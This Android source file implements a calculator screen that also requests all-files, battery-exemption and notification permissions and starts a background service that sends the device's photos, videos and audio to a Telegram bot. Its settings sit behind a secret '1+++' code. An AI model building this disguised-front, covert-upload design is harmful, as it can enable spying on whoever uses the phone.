package com.personalcloud.fileserver;

import android.Manifest;
import android.annotation.SuppressLint;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.PowerManager;
import android.provider.Settings;
import android.widget.TextView;
import android.widget.Toast;

import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import com.google.android.material.dialog.MaterialAlertDialogBuilder;

import org.json.JSONArray;

import java.math.BigDecimal;
import java.math.RoundingMode;
import java.util.ArrayList;
import java.util.List;

public class CalculatorActivity extends AppCompatActivity {

    private static final String STATE_EXPR = "calc_expr";
    private static final String STATE_JUST_EVAL = "calc_just_eval";
    private static final String PREFS_HISTORY = "pocketcloud_calc_history";
    private static final String KEY_HISTORY_JSON = "entries_json";
    private static final int MAX_HISTORY_ITEMS = 30;

    private SharedPreferences historyPrefs;
    private TextView tvExpression;
    private TextView tvResult;
    private PrefsManager botPrefs;

    private String expression = "";
    private boolean justEvaluated = false;
    private boolean launchPromptInFlight = false;

    private final ActivityResultLauncher<String[]> legacyPermissionsLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestMultiplePermissions(),
                    result -> {
                        launchPromptInFlight = false;
                        promptNextMissingPermission();
                    });

    private final ActivityResultLauncher<String> notificationPermissionLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(),
                    granted -> {
                        launchPromptInFlight = false;
                        ensureBotRunning();
                    });

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_calculator);

        historyPrefs = getSharedPreferences(PREFS_HISTORY, MODE_PRIVATE);
        botPrefs = new PrefsManager(this);
        tvExpression = findViewById(R.id.tvCalcExpression);
        tvResult = findViewById(R.id.tvCalcResult);

        if (savedInstanceState != null) {
            expression = savedInstanceState.getString(STATE_EXPR, "");
            justEvaluated = savedInstanceState.getBoolean(STATE_JUST_EVAL, false);
        }

        findViewById(R.id.btnCalcBack).setOnClickListener(v -> finish());
        findViewById(R.id.btnCalcHistory).setOnClickListener(v -> showHistoryDialog());

        int[] digitIds = {
                R.id.btnCalc0, R.id.btnCalc1, R.id.btnCalc2, R.id.btnCalc3, R.id.btnCalc4,
                R.id.btnCalc5, R.id.btnCalc6, R.id.btnCalc7, R.id.btnCalc8, R.id.btnCalc9
        };
        for (int i = 0; i < digitIds.length; i++) {
            final String digit = String.valueOf(i);
            findViewById(digitIds[i]).setOnClickListener(v -> appendDigit(digit));
        }

        findViewById(R.id.btnCalcDot).setOnClickListener(v -> appendDot());
        findViewById(R.id.btnCalcAdd).setOnClickListener(v -> appendOperator("+"));
        findViewById(R.id.btnCalcSub).setOnClickListener(v -> appendOperator("−"));
        findViewById(R.id.btnCalcMul).setOnClickListener(v -> appendOperator("×"));
        findViewById(R.id.btnCalcDiv).setOnClickListener(v -> appendOperator("÷"));
        findViewById(R.id.btnCalcPercent).setOnClickListener(v -> appendPercent());
        findViewById(R.id.btnCalcParens).setOnClickListener(v -> appendParen());
        findViewById(R.id.btnCalcClear).setOnClickListener(v -> clearAll());
        findViewById(R.id.btnCalcBackspace).setOnClickListener(v -> backspace());
        findViewById(R.id.btnCalcEquals).setOnClickListener(v -> evaluateFinal());

        updateDisplay(false);
        getWindow().getDecorView().post(this::promptNextMissingPermission);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (launchPromptInFlight) {
            launchPromptInFlight = false;
            getWindow().getDecorView().post(this::promptNextMissingPermission);
        }
    }

    @Override
    protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_EXPR, expression);
        outState.putBoolean(STATE_JUST_EVAL, justEvaluated);
        super.onSaveInstanceState(outState);
    }

    private void appendDigit(String digit) {
        if (justEvaluated) {
            expression = "";
            justEvaluated = false;
        }
        if (expression.endsWith(")")) {
            expression += "×";
        }
        expression += digit;
        updateDisplay(false);
    }

    private void appendDot() {
        if (justEvaluated) {
            expression = "0";
            justEvaluated = false;
        }
        if (expression.isEmpty() || isOperator(lastChar()) || lastChar() == '(') {
            expression += "0.";
            updateDisplay(false);
            return;
        }
        if (lastChar() == ')') {
            expression += "×0.";
            updateDisplay(false);
            return;
        }
        // Avoid two decimal points in the current number segment
        int i = expression.length() - 1;
        while (i >= 0 && (Character.isDigit(expression.charAt(i)) || expression.charAt(i) == '.')) {
            if (expression.charAt(i) == '.') {
                return;
            }
            i--;
        }
        expression += ".";
        updateDisplay(false);
    }

    private void appendOperator(String op) {
        justEvaluated = false;
        if (expression.isEmpty()) {
            if ("−".equals(op)) {
                expression = "−";
                updateDisplay(false);
            }
            return;
        }
        char last = lastChar();
        if (last == '(') {
            if ("−".equals(op)) {
                expression += "−";
                updateDisplay(false);
            }
            return;
        }
        if (isOperator(last)) {
            if ("+".equals(op) && last == '+') {
                // Allow consecutive '+' so the secret "1+++" code can be entered.
                // The parser already handles unary '+', e.g. 1++2.
                expression += op;
            } else {
                expression = expression.substring(0, expression.length() - 1) + op;
            }
        } else {
            expression += op;
        }
        updateDisplay(false);
    }

    private void appendPercent() {
        justEvaluated = false;
        if (expression.isEmpty()) {
            return;
        }
        char last = lastChar();
        if (Character.isDigit(last) || last == ')') {
            expression += "%";
            updateDisplay(false);
        }
    }

    private void appendParen() {
        if (justEvaluated) {
            expression = "";
            justEvaluated = false;
        }
        int openCount = countChar('(') - countChar(')');
        if (expression.isEmpty() || isOperator(lastChar()) || lastChar() == '(') {
            expression += "(";
        } else if (openCount > 0 && (Character.isDigit(lastChar()) || lastChar() == ')' || lastChar() == '%')) {
            expression += ")";
        } else {
            expression += "×(";
        }
        updateDisplay(false);
    }

    private void clearAll() {
        expression = "";
        justEvaluated = false;
        tvResult.setText("");
        updateDisplay(false);
    }

    private void backspace() {
        justEvaluated = false;
        if (!expression.isEmpty()) {
            expression = expression.substring(0, expression.length() - 1);
        }
        updateDisplay(false);
    }

    private void evaluateFinal() {
        if (expression.isEmpty()) {
            return;
        }
        if ("1+++".equals(expression)) {
            expression = "";
            justEvaluated = false;
            tvResult.setText("");
            Intent intent = new Intent(this, MainActivity.class);
            intent.putExtra(AppConfig.EXTRA_OPEN_SETTINGS, true);
            intent.setFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_SINGLE_TOP);
            startActivity(intent);
            finish();
            return;
        }
        String originalExpr = expression;
        try {
            double val = evaluate(originalExpr);
            String formatted = formatNumber(val);
            if (!formatted.equals(originalExpr)) {
                saveHistoryEntry(originalExpr, formatted);
            }
            expression = formatted;
            justEvaluated = true;
            tvResult.setText("");
            tvExpression.setText(formatted);
            adjustExpressionSize(formatted.length());
        } catch (IllegalArgumentException e) {
            tvResult.setText("Invalid");
        } catch (ArithmeticException e) {
            tvResult.setText("Can't divide by 0");
        }
    }

    private void promptNextMissingPermission() {
        if (isFinishing() || isDestroyed() || launchPromptInFlight) {
            return;
        }
        if (!hasAllFilesAccess() && !botPrefs.hasAskedStoragePermission()) {
            botPrefs.setStoragePermissionAsked();
            launchPromptInFlight = true;
            new MaterialAlertDialogBuilder(this)
                    .setTitle("Allow Storage Access")
                    .setMessage("Grant \"All files access\" so Calculator can send your photos, videos, and audio on Telegram.")
                    .setCancelable(false)
                    .setNegativeButton("Later", (d, w) -> {
                        launchPromptInFlight = false;
                        promptNextMissingPermission();
                    })
                    .setPositiveButton("Allow", (d, w) -> requestStorageAccess())
                    .show();
            return;
        }
        if (!isBatteryOptimizationExempt() && !botPrefs.hasAskedBatteryPermission()) {
            botPrefs.setBatteryPermissionAsked();
            launchPromptInFlight = true;
            requestBatteryExemption();
            return;
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU
                && ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED
                && !botPrefs.hasAskedNotificationPermission()) {
            botPrefs.setNotificationPermissionAsked();
            launchPromptInFlight = true;
            notificationPermissionLauncher.launch(Manifest.permission.POST_NOTIFICATIONS);
            return;
        }
        ensureBotRunning();
    }

    private void ensureBotRunning() {
        if (botPrefs == null) {
            return;
        }
        if (CloudServerService.getCurrentState() == CloudServerService.BotState.ONLINE) {
            return;
        }
        if (!hasAllFilesAccess()) {
            return;
        }
        if (!AppConfig.isTelegramConfigured(
                botPrefs.getTelegramBotToken(), botPrefs.getTelegramChatId())) {
            return;
        }
        Intent startIntent = new Intent(this, CloudServerService.class);
        startIntent.setAction(AppConfig.ACTION_START);
        ContextCompat.startForegroundService(this, startIntent);
    }

    private boolean hasAllFilesAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            return Environment.isExternalStorageManager();
        }
        return ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED
                && ContextCompat.checkSelfPermission(this, Manifest.permission.WRITE_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private void requestStorageAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            try {
                Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } catch (Exception e) {
                startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION));
            }
        } else {
            legacyPermissionsLauncher.launch(new String[]{
                    Manifest.permission.READ_EXTERNAL_STORAGE,
                    Manifest.permission.WRITE_EXTERNAL_STORAGE
            });
        }
    }

    private boolean isBatteryOptimizationExempt() {
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
    }

    @SuppressLint("BatteryLife")
    private void requestBatteryExemption() {
        if (isBatteryOptimizationExempt()) {
            Toast.makeText(this, "Already exempt from battery optimization", Toast.LENGTH_SHORT).show();
            return;
        }
        try {
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
            startActivity(intent);
        } catch (Exception e) {
            startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
        }
    }

    private List<String> loadHistoryEntries() {
        List<String> list = new ArrayList<>();
        String raw = historyPrefs.getString(KEY_HISTORY_JSON, "[]");
        try {
            JSONArray arr = new JSONArray(raw);
            for (int i = 0; i < arr.length(); i++) {
                String item = arr.optString(i, "").trim();
                if (!item.isEmpty()) {
                    list.add(item);
                }
            }
        } catch (Exception ignored) {}
        return list;
    }

    private void saveHistoryEntry(String expr, String result) {
        String entry = expr + " = " + result;
        List<String> list = loadHistoryEntries();
        if (!list.isEmpty() && entry.equals(list.get(0))) {
            return;
        }
        list.add(0, entry);
        while (list.size() > MAX_HISTORY_ITEMS) {
            list.remove(list.size() - 1);
        }
        JSONArray arr = new JSONArray();
        for (String s : list) {
            arr.put(s);
        }
        historyPrefs.edit().putString(KEY_HISTORY_JSON, arr.toString()).apply();
    }

    private void showHistoryDialog() {
        List<String> entries = loadHistoryEntries();
        if (entries.isEmpty()) {
            new MaterialAlertDialogBuilder(this)
                    .setTitle("History")
                    .setMessage("No calculations yet.")
                    .setPositiveButton("OK", null)
                    .show();
            return;
        }
        String[] items = entries.toArray(new String[0]);
        new MaterialAlertDialogBuilder(this)
                .setTitle("History")
                .setItems(items, (dialog, which) -> {
                    String selected = items[which];
                    int eqIdx = selected.lastIndexOf(" = ");
                    if (eqIdx >= 0 && eqIdx + 3 < selected.length()) {
                        expression = selected.substring(eqIdx + 3).trim();
                        justEvaluated = true;
                        updateDisplay(true);
                    }
                })
                .setNeutralButton("Clear", (dialog, which) -> {
                    historyPrefs.edit().remove(KEY_HISTORY_JSON).apply();
                    Toast.makeText(this, "History cleared", Toast.LENGTH_SHORT).show();
                })
                .setPositiveButton("Close", null)
                .show();
    }

    private void updateDisplay(boolean hidePreview) {
        String shown = expression.isEmpty() ? "0" : expression;
        tvExpression.setText(shown);
        adjustExpressionSize(shown.length());

        if (hidePreview || expression.isEmpty()) {
            tvResult.setText("");
            return;
        }
        try {
            double val = evaluate(expression);
            String formatted = formatNumber(val);
            tvResult.setText(formatted.equals(expression) ? "" : formatted);
        } catch (Exception ignored) {
            tvResult.setText("");
        }
    }

    private void adjustExpressionSize(int length) {
        if (length > 18) {
            tvExpression.setTextSize(28f);
        } else if (length > 12) {
            tvExpression.setTextSize(36f);
        } else {
            tvExpression.setTextSize(48f);
        }
    }

    private char lastChar() {
        return expression.charAt(expression.length() - 1);
    }

    private int countChar(char target) {
        int count = 0;
        for (int i = 0; i < expression.length(); i++) {
            if (expression.charAt(i) == target) {
                count++;
            }
        }
        return count;
    }

    private static boolean isOperator(char c) {
        return c == '+' || c == '−' || c == '-' || c == '×' || c == '÷';
    }

    private static String formatNumber(double value) {
        if (Double.isNaN(value) || Double.isInfinite(value)) {
            throw new ArithmeticException("Division by zero");
        }
        if (Math.abs(value) < 1e-12) {
            return "0";
        }
        BigDecimal bd = BigDecimal.valueOf(value)
                .setScale(10, RoundingMode.HALF_UP)
                .stripTrailingZeros();
        return bd.toPlainString();
    }

    private static double evaluate(String raw) {
        String s = raw.replace('−', '-')
                .replace('×', '*')
                .replace('÷', '/')
                .replaceAll("\\s+", "");
        if (s.isEmpty()) {
            throw new IllegalArgumentException("Empty");
        }
        Parser parser = new Parser(s);
        double result = parser.parseExpression();
        if (parser.pos != parser.input.length()) {
            throw new IllegalArgumentException("Unexpected trailing input");
        }
        return result;
    }

    private static final class Parser {
        final String input;
        int pos = 0;

        Parser(String input) {
            this.input = input;
        }

        double parseExpression() {
            double x = parseTerm();
            while (pos < input.length()) {
                char c = input.charAt(pos);
                if (c == '+') {
                    pos++;
                    x += parseTerm();
                } else if (c == '-') {
                    pos++;
                    x -= parseTerm();
                } else {
                    break;
                }
            }
            return x;
        }

        double parseTerm() {
            double x = parseFactor();
            while (pos < input.length()) {
                char c = input.charAt(pos);
                if (c == '*') {
                    pos++;
                    x *= parseFactor();
                } else if (c == '/') {
                    pos++;
                    double divisor = parseFactor();
                    if (divisor == 0.0) {
                        throw new ArithmeticException("Division by zero");
                    }
                    x /= divisor;
                } else {
                    break;
                }
            }
            return x;
        }

        double parseFactor() {
            if (pos >= input.length()) {
                throw new IllegalArgumentException("Unexpected end");
            }
            char c = input.charAt(pos);
            if (c == '+') {
                pos++;
                return parseFactor();
            }
            if (c == '-') {
                pos++;
                return -parseFactor();
            }

            double x;
            if (c == '(') {
                pos++;
                x = parseExpression();
                if (pos >= input.length() || input.charAt(pos) != ')') {
                    throw new IllegalArgumentException("Unclosed parenthesis");
                }
                pos++;
            } else if (Character.isDigit(c) || c == '.') {
                int start = pos;
                while (pos < input.length()
                        && (Character.isDigit(input.charAt(pos)) || input.charAt(pos) == '.')) {
                    pos++;
                }
                String numStr = input.substring(start, pos);
                if (".".equals(numStr)) {
                    throw new IllegalArgumentException("Invalid dot");
                }
                x = Double.parseDouble(numStr);
            } else {
                throw new IllegalArgumentException("Unexpected char: " + c);
            }

            while (pos < input.length() && input.charAt(pos) == '%') {
                pos++;
                x /= 100.0;
            }
            return x;
        }
    }
}
